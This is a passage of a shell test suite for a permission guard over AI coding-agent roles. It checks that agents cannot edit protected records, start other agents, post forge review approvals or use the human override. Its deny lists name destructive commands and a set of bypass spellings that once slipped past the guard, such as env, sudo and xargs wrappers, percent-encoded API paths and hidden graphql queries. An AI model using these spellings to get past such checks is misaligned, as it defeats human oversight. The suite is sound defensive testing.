  _gws; mkdir -p "$T/.cel/products/widget/lead"
  assert_eq "$(CEL_ROLE=lead guard_role_of "$T/.cel/products/widget/lead")" lead
  assert_eq "$(CEL_ROLE=lead guard_role_of "$T/repos/widget")" lead
  rm -rf "$T"
}
test_lead_runs_its_seat_verbs_mail_questions_and_reads() {
  _team_ws
  local L="$T/.cel/products/widget/lead" c
  mkdir -p "$L"
  for c in 'cel backlog add --title "Sign in" --acceptance-file /tmp/a.yaml' 'cel backlog rank b1 1' 'cel backlog ready b1' \
           "cel backlog accept b1 --pr widget#3 --head $(printf 'a%.0s' {1..40})" 'cel backlog reject b1 --pr widget#3 --head x --note no' \
           'cel backlog list --json' 'cel inbox read' 'cel inbox send widget-orch "b1 is ready"' 'cel talk reply 0a1b2c3d --file /tmp/reply.md' \
           'cel decide ask --title t --option a::b --topic product' 'cel decide todo --title t --happened h --action a' 'cel decide list' 'cel decide withdraw 1 --why done' \
           'cel pr view widget#3 --json' 'cel pr checks widget#3' 'cel ci list widget --sha abc' 'cel fleet' 'cel agent list' \
           'cel team status login' "git -C $T/repos/widget log --oneline -3" "git -C $T/repos/widget diff main...HEAD" \
           "cat $T/repos/widget/README.md" "echo notes > $L/b1.md" 'mkdir -p drafts' "printf x > /tmp/lead-scratch"; do
    assert_eq "$(_lead guard_classify lead "$c")" allow || { echo "refused: $c"; rm -rf "$T"; return 1; }
  done
  assert_eq "$(_lead guard_classify_path lead "$L/b1.md")" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(CWD="$L" _lead guard_classify_path lead notes.md)" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
test_lead_is_refused_builder_verbs_code_landing_and_agents() {
  _team_ws
  local L="$T/.cel/products/widget/lead" c r
  mkdir -p "$L"
  for c in 'cel backlog take b1' 'cel backlog link b1 --pr widget#3' 'cel backlog built b1' 'cel backlog release b1 --why x' \
           'cel pr land widget#3' 'cel solo land widget#3' 'cel here land 3' 'cel pr review widget#3 approved --head x --by y' \
           'gh pr merge 3' 'gh api -X PUT repos/o/r/pulls/3/merge' 'cel pr open widget --head b --base main --title t --body-file f' \
           'gh pr create --fill' 'gh pr comment 3 -b hi' 'cel pr close widget#3' 'cel ci rerun widget 9' \
           "git -C $T/repos/widget commit -m x" "git -C $T/repos/widget push origin HEAD" "cd $T && git commit -am x" \
           "git -C $T/repos/widget checkout -b x" "echo x > $T/repos/widget/src/a.ts" "sed -i s/a/b/ $T/workspace.yaml" \
           "rm -rf $T/.cel/teams/login" 'cel agent start solo --product widget' 'cel run orchestrator --product widget' \
           'cel agent start reviewer --repo widget --pr 3' 'cel agent start lead --product widget --restart' \
           'herdr agent start x --kind pi' 'herdr pane send-text w:p1 hi' 'cel ws up alpha' \
           'cel team start login --product widget' 'cel team add login builder' 'cel team event login decision' \
           'cel mode widget solo' 'cel learn add "x"' 'cel update' 'cel decide answer 1 a' 'cel decide drop 1 --why x' \
           'cel serve widget' 'cel review sync'; do
    _deny "$(_lead guard_classify lead "$c")" "lead: $c" || { rm -rf "$T"; return 1; }
  done
  # by launch role wherever it stands: in a checkout, at the workspace root
  for c in "$T/repos/widget" "$T"; do
    _deny "$(CWD="$c" _lead guard_classify "$(CEL_ROLE=lead guard_role_of "$c")" 'git commit -am x')" "lead at $c: commit" || { rm -rf "$T"; return 1; }
  done
  for c in "$T/repos/widget/src/a.ts" "$T/workspace.yaml" "$T/.cel/products/widget/backlog.yaml" "$TD/brief.md"; do
    _deny "$(_lead guard_classify_path lead "$c")" "lead edits $c" || { rm -rf "$T"; return 1; }
  done
  # No one-off: nobody stands over a lead's pane to approve one.
  for c in 'CEL_GUARD_ALLOW_ONCE=1 git push origin main' 'CEL_GUARD_ALLOW_ONCE=1 cel pr land widget#3'; do
    ! CEL_ROLE=lead guard_override_honoured lead "$c" || { echo "the one-off covered a lead: $c"; rm -rf "$T"; return 1; }
  done
  # A lead with no launch scope stands nowhere: refused everything.
  _deny "$(CEL_WORKSPACE='' CEL_PRODUCT='' CEL_ROLE=lead guard_classify lead 'cel backlog list')" "lead with no scope" || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# The builder does not start its own lead: core (or the owner) does.
test_a_solo_agent_does_not_start_a_lead() {
  local c
  for c in 'cel agent start lead --product widget' 'cel run lead --product widget' 'cel agent restart lead --product widget'; do
    _deny "$(CEL_ROLE=solo guard_classify solo "$c")" "solo: $c" || return 1
  done
}
# WHICH PERSON A LOGIN IS (me:) lives in workspace.local.yaml: no agent
# writes it, by shell or edit tool, in any role; reading it stays open.
test_no_agent_writes_workspace_local_yaml() {
  _gws
  local L="$T/workspace.local.yaml" r c
  printf 'me: jo\n' > "$L"
  for r in solo orchestrator root core other; do
    for c in "echo me: sam > $L" "printf 'me: sam' >>$L" "sed -i s/jo/sam/ $L" "yq -i .me=\"sam\" $L" \
             "cp /tmp/x $L" "mv /tmp/x $L" "rm $L" "tee $L" "cd $T && echo me: sam > workspace.local.yaml" \
             "cd $T && rm -f *.yaml" "cd $T && cp /tmp/x workspace.local.*"; do
      _deny "$(guard_classify "$r" "$c")" "$r: $c" || { rm -rf "$T"; return 1; }
    done
    _deny "$(guard_classify_path "$r" "$L")" "$r edits $L" || { rm -rf "$T"; return 1; }
    _deny "$(_GUARD_CWD="$T" guard_classify_path "$r" workspace.local.yaml)" "$r edits it, relative" || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "cat $L")" allow
    assert_eq "$(guard_classify_read "$r" "$L")" allow
  done
  # its example, and a yaml outside a workspace folder, are not it
  assert_eq "$(guard_classify solo "cp /tmp/x $T/workspace.local.example.yaml")" allow
  assert_eq "$(guard_classify solo 'cd /tmp && rm -f *.yaml')" allow
  rm -rf "$T"
}
# A PRODUCT'S BACKLOG CHANGES THROUGH `cel backlog` ONLY (lib/backlog.sh): no
# role writes its store by shell or edit tool, however the path is spelled
# or from wherever the command stands; reading it stays open to everyone.
test_backlog_store_is_written_only_through_cel_backlog() {
  _team_ws
  local B="$T/.cel/products/widget" c r
  mkdir -p "$B/lead"; printf 'product: widget\nnext: 1\nitems: []\n' > "$B/backlog.yaml"
  for r in solo orchestrator root core other; do
    for c in "echo x > $B/backlog.yaml" "printf x >>$B/backlog.lock" "sed -i s/a/b/ $B/backlog.yaml" \
             "yq -i .next=2 $B/backlog.yaml" "cp /tmp/x $B/backlog.yaml" "rm -rf $B" "mv $B/backlog.yaml /tmp/y" \
             "jq . /tmp/x | tee $B/backlog.cache.json" "cd $T && rm .cel/products/widget/backlog.log.jsonl"; do
      _deny "$(guard_classify "$r" "$c")" "$r: $c" || { rm -rf "$T"; return 1; }
    done
    _deny "$(_GUARD_CWD="$B" guard_classify "$r" 'rm -f backlog.*')" "$r: rm -f backlog.* in the product folder" || { rm -rf "$T"; return 1; }
    _deny "$(_GUARD_CWD="$B" guard_classify "$r" 'rm -f *')" "$r: rm -f * in the product folder" || { rm -rf "$T"; return 1; }
    _deny "$(_GUARD_CWD="$T" guard_classify "$r" 'cd .cel/products/widget && truncate -s0 backlog.yaml')" "$r: cd, then truncate" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify_path "$r" "$B/backlog.yaml")" "$r edits the store" || { rm -rf "$T"; return 1; }
    _deny "$(_GUARD_CWD="$B" guard_classify_path "$r" backlog.yaml)" "$r edits the store, relative" || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "cat $B/backlog.yaml")" allow
    assert_eq "$(guard_classify "$r" "yq . $B/backlog.yaml")" allow
    assert_eq "$(_GUARD_CWD="$B" guard_classify "$r" 'ls *')" allow
    assert_eq "$(guard_classify "$r" 'cel backlog list --product widget --json')" allow
    assert_eq "$(guard_classify_read "$r" "$B/backlog.yaml")" allow
  done
  for r in solo orchestrator root other; do
    assert_eq "$(guard_classify_path "$r" "$B/lead/notes.md")" allow
    assert_eq "$(guard_classify "$r" "echo x > $B/lead/notes.md")" allow
  done
  # A read-only team member reads the backlog, and writes neither it nor its store.
  assert_eq "$(_ro guard_classify member 'cel backlog list --product widget')" allow
  assert_eq "$(_ro guard_classify member 'cel backlog show b1 --json')" allow
  _deny "$(_ro guard_classify member 'cel backlog add --title x')" "qa: cel backlog add" || { rm -rf "$T"; return 1; }
  _deny "$(_ro guard_classify member "echo x > $B/backlog.yaml")" "qa: shell write" || { rm -rf "$T"; return 1; }
  _deny "$(_ro guard_classify_path member "$B/backlog.yaml")" "qa: edit tool" || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# THE RISK CHECKPOINT'S CALLS ARE WRITTEN BY cel pr land AND cel checkpoint
# record ONLY (lib/checkpoint.sh): no role writes <ws>/.cel/checkpoint/ by
# shell or edit tool, however it is spelled; everyone reads it. A product
# repo's own .cel/checkpoint/ is a repo file like any other.
test_checkpoint_record_is_written_only_by_its_two_writers() {
  _team_ws
  local C="$T/.cel/checkpoint" c r
  mkdir -p "$C" "$T/repos/widget/.cel/checkpoint"; printf '{}\n' > "$C/widget.jsonl"
  for r in solo orchestrator root core other; do
    for c in "echo x > $C/widget.jsonl" "printf x >>$C/widget.jsonl" "sed -i s/ask/land/ $C/widget.jsonl" \
             "cp /tmp/x $C/widget.jsonl" "rm -rf $C" "mv $C/widget.jsonl /tmp/y" "truncate -s0 $C/widget.jsonl" \
             "jq . /tmp/x | tee $C/widget.jsonl" "cd $T && rm .cel/checkpoint/widget.jsonl" "rm -f $T/.cel/check*"; do
      _deny "$(guard_classify "$r" "$c")" "$r: $c" || { rm -rf "$T"; return 1; }
    done
    _deny "$(_GUARD_CWD="$C" guard_classify "$r" 'rm -f *')" "$r: rm -f * in the record folder" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify_path "$r" "$C/widget.jsonl")" "$r edits a record" || { rm -rf "$T"; return 1; }
    _deny "$(_GUARD_CWD="$T/.cel" guard_classify_path "$r" checkpoint/widget.jsonl)" "$r edits a record, relative" || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "cat $C/widget.jsonl")" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "jq -c . $C/widget.jsonl")" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" 'cel checkpoint record widget#7')" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" 'cel checkpoint show widget#7 --json')" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" 'cel checkpoint gate --product widget')" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" 'cel checkpoint replay --dry-run')" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify_read "$r" "$C/widget.jsonl")" allow || { rm -rf "$T"; return 1; }
  done
  assert_eq "$(guard_classify solo "echo '{}' > $T/repos/widget/.cel/checkpoint/rules.json")" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(guard_classify_path solo "$T/repos/widget/.cel/checkpoint/rules.json")" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# A PRODUCT'S PIPELINE IS THE OWNER'S (docs/pipelines.md): no role writes
# <ws>/.cel/pipelines/ by shell or edit tool, however it is spelled, so no
# agent edits the file that judges its own work; everyone reads it and runs
# cel pipeline validate. A product repo's own .cel/pipelines/ is a repo file.
test_pipeline_file_is_the_owners_to_edit() {
  _team_ws
  local P="$T/.cel/pipelines" c r
  mkdir -p "$P" "$T/repos/widget/.cel/pipelines"; printf 'pipeline: widget\n' > "$P/widget.yaml"
  for r in solo orchestrator root core other; do
    for c in "echo x > $P/widget.yaml" "printf x >>$P/widget.yaml" "sed -i s/budget_usd/b/ $P/widget.yaml" \
             "cp /tmp/x $P/widget.yaml" "rm -rf $P" "mv $P/widget.yaml /tmp/y" "truncate -s0 $P/widget.yaml" \
             "yq . /tmp/x | tee $P/widget.yaml" "cd $T && rm .cel/pipelines/widget.yaml" "rm -f $T/.cel/pipe*"; do
      _deny "$(guard_classify "$r" "$c")" "$r: $c" || { rm -rf "$T"; return 1; }
    done
    _deny "$(_GUARD_CWD="$P" guard_classify "$r" 'rm -f *')" "$r: rm -f * in the pipelines folder" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify_path "$r" "$P/widget.yaml")" "$r edits a pipeline" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify_path "$r" "$P/gadget.yaml")" "$r writes a new pipeline" || { rm -rf "$T"; return 1; }
    _deny "$(_GUARD_CWD="$T/.cel" guard_classify_path "$r" pipelines/widget.yaml)" "$r edits a pipeline, relative" || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "cat $P/widget.yaml")" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "yq . $P/widget.yaml")" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" 'cel pipeline validate widget')" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify "$r" "cel pipeline validate $P/widget.yaml --json")" allow || { rm -rf "$T"; return 1; }
    assert_eq "$(guard_classify_read "$r" "$P/widget.yaml")" allow || { rm -rf "$T"; return 1; }
  done
  assert_eq "$(guard_classify solo "echo x > $T/repos/widget/.cel/pipelines/widget.yaml")" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(guard_classify_path solo "$T/repos/widget/.cel/pipelines/widget.yaml")" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# `cel agent start member` is cel team add's: refused to every role, `other` (a
# reviewer's pane) included.
test_no_role_runs_cel_run_member() {
  local r
  for r in solo orchestrator root core other; do
    _deny "$(guard_classify "$r" 'cel agent start member --workspace alpha --team login --member widget-login-qa')" "$r cel agent start member" || return 1
    _deny "$(guard_classify "$r" 'cd /x && /home/u/bin/cel --workspace alpha run member --team login --member q')" "$r spelled cel agent start member" || return 1
  done
}
# The claude hook: a member pane is guarded by its env, gets no one-off
# override, and `other` panes are refused the tokens and `cel agent start member`.
test_hook_guards_member_panes_and_launch_tokens() {
  _team_ws
  CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=qa CEL_TEAM_MEMBER=widget-login-qa \
    _hook "$TD" Bash '{"command":"git commit -m x"}' && { echo "hook let a qa member commit"; rm -rf "$T"; return 1; }
  assert_contains "$HOOK_ERR" "celestial guard (member pane)"
  CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=qa CEL_TEAM_MEMBER=widget-login-qa \
    _hook "$TD" Bash '{"command":"CEL_GUARD_ALLOW_ONCE=1 git commit -m x"}' && { echo "a member used the one-off override"; rm -rf "$T"; return 1; }
  case "$HOOK_ERR" in *ALLOW_ONCE*) echo "a member was offered the override"; rm -rf "$T"; return 1;; esac
  _hook /tmp Read "{\"file_path\":\"$TD/launch/a.token\"}" \
    && { echo "hook let an other pane read a launch token"; rm -rf "$T"; return 1; }
  _hook /tmp Bash '{"command":"cel agent start member --team login --member q"}' \
    && { echo "hook let an other pane run cel agent start member"; rm -rf "$T"; return 1; }
  _hook /tmp Bash '{"command":"git push origin main"}' || { echo "other pane blocked: $HOOK_ERR"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# A member's guard that cannot run refuses; everyone else's fails open -
# except for a command that looks like a forge review verdict.
test_hook_fails_closed_for_a_member_only() {
  local R; R="$(mktemp -d)"
  CEL_ROOT="$R" CEL_ROLE=member _hook /tmp Bash '{"command":"ls"}' && { echo "a broken guard let a member through"; rm -rf "$R"; return 1; }
  CEL_ROOT="$R" CEL_ROLE=lead _hook /tmp Bash '{"command":"ls"}' && { echo "a broken guard let a lead through"; rm -rf "$R"; return 1; }
  CEL_ROOT="$R" _hook /tmp Bash '{"command":"ls"}' || { echo "a broken guard blocked a non-member"; rm -rf "$R"; return 1; }
  CEL_ROOT="$R" _hook /tmp/reviews/widget-pr-3 Bash '{"command":"git diff origin/main...HEAD","description":"reviews"}' \
    || { echo "a broken guard blocked a reviewer's read: $HOOK_ERR"; rm -rf "$R"; return 1; }
  local c
  for c in 'gh pr review 3 --approve' 'GH_REPO=o/r gh pr review 3 -a' 'gh api -X POST repos/o/r/pulls/3/reviews' \
           'gh api graphql --input q.json' 'tea pr r 3' 'gh alias set ap x'; do
    CEL_ROOT="$R" CEL_ROLE=solo _hook /tmp Bash "{\"command\":\"$c\"}" \
      && { echo "a broken guard let a verdict through: $c"; rm -rf "$R"; return 1; }
    assert_contains "$HOOK_ERR" "forge review verdict" || { rm -rf "$R"; return 1; }
  done
  rm -rf "$R"
}
# THE PRODUCT AGENT LEADS TEAMS: `cel team ...` is its own, as solo agent or
# orchestrator.
test_product_agent_may_run_cel_team() {
  local r c
  for r in solo orchestrator; do
    for c in 'cel team start login --product widget --repo widget' 'cel team add login builder --focus backend --owns "src/**"' \
             'cel team status login --json' 'cel team retire login widget-login-qa' 'cel team close login' 'cel team cap login 5'; do
      assert_eq "$(guard_classify "$r" "$c")" allow || { echo "$r refused: $c"; return 1; }
    done
  done
}

# --- a forge review verdict is a person's -----------------------------------
# No agent posts an approval or a request for changes to a forge, in any role
# and in any spelling the guard parses (gh pr review, gh api at a PR's
# reviews, curl at a forge API, tea): an agent's verdict is recorded with
# `cel solo review`. A comment stays wherever it was allowed.
_FV_ROLES=( "core|repos/widget" "solo|repos/widget" "member|TD" "lane|.cel/solo/widget/x"
            "lead|.cel/products/widget/lead" "reviewer|/tmp" "|repos/widget" "|" "|/tmp" )
_fv() { # <CEL_ROLE> <cwd: relative to $T, TD, or absolute> <command> -> its verdict for that pane
  local r="$1" cwd="$2"
  case "$cwd" in TD) cwd="$TD" ;; /*) ;; "") cwd="$T" ;; *) cwd="$T/$cwd" ;; esac
  if [ "$r" = member ]; then
    CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=qa CEL_TEAM_MEMBER=widget-login-qa \
      _GUARD_CWD="$cwd" guard_classify member "$3"
  elif [ "$r" = lead ]; then
    # a lead launched for widget, with the scope its launch gives it
    CEL_ROLE=lead CEL_WORKSPACE="$T" CEL_PRODUCT=widget _GUARD_CWD="$cwd" guard_classify lead "$3"
  else
    CEL_ROLE="$r" _GUARD_CWD="$cwd" guard_classify "$(CEL_ROLE="$r" guard_role_of "$cwd")" "$3"
  fi
}
test_no_role_posts_a_forge_review_verdict() {
  _team_ws
  local e c v
  for e in "${_FV_ROLES[@]}"; do
    for c in 'gh pr review 3 --approve' 'gh pr review --approve 3' 'gh pr review 3 -a' 'gh pr review -a 3' \
             'gh pr review 3 --approve=true' 'gh pr review 3 --request-changes -b "fix it"' 'gh pr review 3 -r -b x' \
             'gh pr review 3 --request-changes=true --body x' 'gh pr review 3 -b "looks right" -a' 'gh pr review 3 -cr' \
             'gh pr review -R o/r 3 -a' 'gh -R o/r pr review 3 --approve' 'gh pr review 3 --repo=o/r --approve' \
             'gh pr review https://github.com/o/r/pull/3 --approve' '/usr/bin/gh pr review 3 --approve' \
             'cd /x && gh pr review 3 -a' 'bash -c "gh pr review 3 --approve"' 'GH_REPO=o/r gh pr review 3 -a' \
             'gh api repos/o/r/pulls/3/reviews -f event=APPROVE' 'gh api -X POST /repos/o/r/pulls/3/reviews' \
             'gh api --method=POST repos/{owner}/{repo}/pulls/3/reviews --input body.json' \
             'gh api repos/o/r/pulls/3/reviews/77/events -f event=REQUEST_CHANGES' \
             'gh api -X PUT repos/o/r/pulls/3/reviews/77/dismissals -f message=x' \
             'gh api https://api.github.com/repos/o/r/pulls/3/reviews -F event=APPROVE' \
             'gh api graphql -f query="mutation { addPullRequestReview(input: {pullRequestId: \"x\", event: APPROVE}) { clientMutationId } }"' \
             'gh api graphql -f query="mutation { submitPullRequestReview(input: {pullRequestReviewId: \"x\", event: APPROVE}) { clientMutationId } }"' \
             'curl -X POST http://forgejo.internal/api/v1/repos/o/r/pulls/3/reviews -d {"event":"APPROVED"}' \
             'curl -s -d @body.json https://api.github.com/repos/o/r/pulls/3/reviews' \
             'curl -XPOST http://forgejo.internal/api/v1/repos/o/r/pulls/3/reviews/9/dismissals' \
             'tea pr approve 3' 'tea pulls lgtm 3' 'tea pr reject 3 no' 'tea pr review 3' 'tea --repo o/r pr a 3' \
             'tea api -X POST repos/o/r/pulls/3/reviews -f event=APPROVED'; do
      v="$(_fv "${e%%|*}" "${e#*|}" "$c")"
      case "$v" in deny*cel\ pr\ review*) ;; *) echo "CEL_ROLE=${e%%|*} at ${e#*|}: '$c' -> $v"; rm -rf "$T"; return 1 ;; esac
    done
  done
  rm -rf "$T"
}
# The spellings that slipped past the first cut (review of #278): a graphql
# query the guard cannot read (a file, stdin, an expansion, a `$(...)`); a
# wrapper with options that take a value, or given by path (env -u X,
# /usr/bin/env, xargs -n1 / -I{}, sudo -u, timeout --signal); a path that is
# percent-encoded, has a fragment, other case or doubled slashes, goes
# through repositories/<id>, or is split by a newline; a newline as the
# command separator; tea's verbs by prefix (`tea pr r` is reject). Every role
# is refused each, with no one-off.
test_no_role_posts_a_forge_verdict_by_a_bypass_spelling() {
  _team_ws
  local e c v
  for e in "${_FV_ROLES[@]}"; do
    for c in 'gh api graphql -F query=@q.graphql' 'gh api graphql -f query=@q' 'gh api graphql --input -' \
             'gh api graphql --input q.json' 'gh api graphql --input=q.json' 'gh api graphql -Fquery=@q.graphql' \
             'gh api graphql --field=query=@q.graphql' 'gh api graphql -f query=$Q' 'gh api graphql -f query="$(cat q.graphql)"' \
             'gh api https://api.github.com/graphql -F query=@q.graphql' \
             'env -u X gh pr review 5 -a' '/usr/bin/env gh pr review -a' 'env -C /tmp gh pr review 5 --approve' \
             'xargs -n1 gh pr review -a' 'xargs -n 1 gh pr review -a' 'xargs -I{} gh pr review {} -a' 'xargs -I {} gh pr review {} -a' \
             'sudo gh pr review 5 -a' 'sudo -u root gh pr review 5 -a' '/usr/bin/sudo -E gh pr review 5 -a' \
             'timeout --signal=KILL 5 gh pr review 5 -a' 'timeout -s KILL 5 gh pr review 5 -a' 'nice -n 5 gh pr review 5 -a' \
             'gh api -X POST repos/o/r/pulls/5/%72eviews' 'gh api -X POST repos/o/r/pulls/5%2Freviews' \
             'gh api -X POST repos/o/r/pulls/5/reviews#x' 'gh api -X POST repos/o/r/pulls/5/REVIEWS' \
             'gh api -X POST repos/o/r/pulls/5//reviews' 'gh api -X POST repositories/9/pulls/5/reviews' \
             $'gh api -X POST "repos/o/r/pulls/5/re\nviews"' $'true\ngh pr review 5 -a' \
             'curl -XPOST https://api.github.com/repos/o/r/pulls/5/%72eviews' \
             'tea pr r 5' 'tea pr rej 5 no' 'tea pr rev 5' 'tea pr ap 5' 'tea pr l 5' 'tea pull a 5' 'tea pu approve 5'; do
      v="$(_fv "${e%%|*}" "${e#*|}" "$c")"
      case "$v" in deny*cel\ pr\ review*) ;; *) echo "CEL_ROLE=${e%%|*} at ${e#*|}: '$c' -> $v"; rm -rf "$T"; return 1 ;; esac
      ! guard_override_honoured solo "CEL_GUARD_ALLOW_ONCE=1 $c" || { echo "the override covers '$c'"; rm -rf "$T"; return 1; }
    done
  done
  # a graphql read the guard can read, and tea's non-verdict verbs, are not verdicts
  for c in 'gh api graphql -f query="query { viewer { login } }"' 'tea pr reply 5 1 x' 'tea pr resolve 9' \
           'tea pr reopen 5' 'tea pr 5' 'xargs -r gh pr view 5' 'env -u X gh pr review 5 --comment -b ok'; do
    case "$(_fv solo repos/widget "$c")" in *cel\ pr\ review*) echo "refused as a verdict: '$c'"; rm -rf "$T"; return 1 ;; esac
  done
  rm -rf "$T"
}
# A gh alias hides what a later gh command runs (`gh alias set ap "pr review
# --approve"`, then `gh ap 5`), so no role sets, imports or deletes one, and
# no one-off covers it. Listing aliases is a read.
test_no_role_writes_a_gh_alias() {
  _team_ws
  local e c v
  for e in "${_FV_ROLES[@]}"; do
    for c in 'gh alias set ap "pr review --approve"' 'gh alias set --shell ap "gh pr review -a"' 'gh alias import aliases.yml' \
             'gh alias import -' 'gh alias delete ap' '/usr/bin/gh alias set ap "pr review -a"' 'env -u X gh alias set ap x'; do
      v="$(_fv "${e%%|*}" "${e#*|}" "$c")"
      case "$v" in deny*gh\ alias*) ;; *) echo "CEL_ROLE=${e%%|*} at ${e#*|}: '$c' -> $v"; rm -rf "$T"; return 1 ;; esac
      ! guard_override_honoured solo "CEL_GUARD_ALLOW_ONCE=1 $c" || { echo "the override covers '$c'"; rm -rf "$T"; return 1; }
    done
  done
  case "$(_fv solo repos/widget 'gh alias list')" in *gh\ alias*) echo "gh alias list refused"; rm -rf "$T"; return 1 ;; esac
  rm -rf "$T"
}
# A comment, a comment-only review and every read of reviews are not
# verdicts: no role is refused them as one, and the roles that comment today
# still may.
test_forge_review_comments_and_reads_are_not_verdicts() {
  _team_ws
  local e c v r
  for e in "${_FV_ROLES[@]}"; do
    r="${e%%|*}"
    for c in 'gh pr review 3 --comment -b "looks right"' 'gh pr review 3 -c -b x' 'gh pr review 3 -ba' \
             'gh pr review 3 --comment --body-file notes.md' 'gh pr comment 3 --body "please --approve -a"' \
             'gh pr view 3 --json reviews' 'gh api repos/o/r/pulls/3/reviews' 'gh api repos/o/r/pulls/3/reviews/77' \
             'curl -s https://api.github.com/repos/o/r/pulls/3/reviews' 'tea api repos/o/r/pulls/3/reviews' \
             'cel forge pr reviews widget#3'; do
      v="$(_fv "$r" "${e#*|}" "$c")"
      case "$v" in *cel\ pr\ review*) echo "CEL_ROLE=$r at ${e#*|}: '$c' refused as a verdict"; rm -rf "$T"; return 1 ;; esac
      case "$r:$c" in member:gh\ pr\ *|member:cel\ *|member:tea\ *|member:curl\ *) continue ;; esac
      # A lead writes to no forge: a comment or comment-only review is refused
      # (as a forge write, never as a verdict); its reads stay open.
      case "$r:$c" in lead:gh\ pr\ review\ *|lead:gh\ pr\ comment\ *)
        case "$v" in "deny the product lead writes to no forge"*) continue ;; esac
        echo "CEL_ROLE=lead at ${e#*|}: '$c' -> $v"; rm -rf "$T"; return 1 ;;
      esac
      assert_eq "$v" allow || { echo "CEL_ROLE=$r at ${e#*|}: '$c'"; rm -rf "$T"; return 1; }
    done
  done
  rm -rf "$T"
}
# THE HUMAN'S ONE-OFF does not cover a forge verdict: a person approves on
# the forge themselves, so no adapter honours CEL_GUARD_ALLOW_ONCE=1 for one,
# or offers it. The override is spelled exactly (`=11` is not it).
test_hook_override_does_not_cover_a_forge_verdict() {
  _gws
  _hook "$T/repos/widget" Bash '{"command":"CEL_GUARD_ALLOW_ONCE=1 gh pr review 3 --approve"}' \
    && { echo "the override posted an approval"; rm -rf "$T"; return 1; }
  assert_contains "$HOOK_ERR" "cel pr review" || { rm -rf "$T"; return 1; }
  case "$HOOK_ERR" in *"prefix it"*) echo "the override was offered for a verdict"; rm -rf "$T"; return 1;; esac
  _hook /tmp Bash '{"command":"CEL_GUARD_ALLOW_ONCE=1 tea pr approve 3"}' \
    && { echo "a pane outside the plane approved"; rm -rf "$T"; return 1; }
  _hook "$T/repos/widget" Bash '{"command":"CEL_GUARD_ALLOW_ONCE=11 git commit -m x"}' \
    && { echo "CEL_GUARD_ALLOW_ONCE=11 was taken as the override"; rm -rf "$T"; return 1; }
  _hook "$T/repos/widget" Bash '{"command":"CEL_GUARD_ALLOW_ONCE=1 gh pr review 3 --comment -b x"}' \
    || { echo "the override refused a comment: $HOOK_ERR"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# The omp/pi adapter asks the same classifier, override included.
_omp_guard() { # <cwd> <command> -> the adapter's tool_call result as JSON (null: allowed)
  (cd "$1" && HOOK="${_OMP_HOOK:-$CEL_ROOT/tools/hooks/orchestrator-guard.omp.ts}" CMD="$2" node --no-warnings - <<'JS'
(async () => {
  let handler;
  (await import(process.env.HOOK)).default({ on(_e, f) { handler = f; } });
  console.log(JSON.stringify((await handler({ toolName: "bash", input: { command: process.env.CMD } })) ?? null));
  process.exit(0);
})();
JS
  )
}
test_omp_adapter_refuses_a_forge_verdict_and_override() {
  _gws
  local out
  out="$(CEL_ROLE=solo _omp_guard "$T/repos/widget" 'gh pr review 3 --approve')"
  assert_contains "$(jq -r .reason <<<"$out")" "cel pr review" || { rm -rf "$T"; return 1; }
  out="$(CEL_ROLE=solo _omp_guard "$T/repos/widget" 'CEL_GUARD_ALLOW_ONCE=1 gh pr review 3 -a')"
  assert_eq "$(jq -r .block <<<"$out")" true || { rm -rf "$T"; return 1; }
  case "$(jq -r .reason <<<"$out")" in *"prefix it"*) echo "omp offered the override for a verdict"; rm -rf "$T"; return 1;; esac
  out="$(CEL_ROLE=reviewer _omp_guard /tmp 'gh api -X POST repos/o/r/pulls/3/reviews -f event=APPROVE')"
  assert_eq "$(jq -r .block <<<"$out")" true || { rm -rf "$T"; return 1; }
  assert_eq "$(CEL_ROLE= _omp_guard "$T/repos/widget" 'CEL_GUARD_ALLOW_ONCE=1 git commit -m x')" null || { rm -rf "$T"; return 1; }
  assert_eq "$(CEL_ROLE=solo _omp_guard "$T/repos/widget" 'gh pr review 3 --comment -b x')" null || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# The omp adapter's own failure (no classifier: CEL_ROOT points nowhere) is
# open for a non-member - but never for a command that looks like a verdict.
test_omp_adapter_fails_closed_on_a_verdict_shaped_command() {
  local R c out; R="$(mktemp -d)"
  local hook="$CEL_ROOT/tools/hooks/orchestrator-guard.omp.ts"
  for c in 'gh pr review 3 --approve' 'gh api -X POST repos/o/r/pulls/3/%72eviews' 'gh api graphql -F query=@q.graphql' \
           'gh api graphql --input -' 'tea pr r 3' 'tea pulls lgtm 3' 'gh alias set ap "pr review -a"' \
           'env -u X gh pr review 3 -a' 'CEL_GUARD_ALLOW_ONCE=1 gh pr review 3 -a'; do
    out="$(_OMP_HOOK="$hook" CEL_ROOT="$R" CEL_ROLE=solo _omp_guard /tmp "$c")"
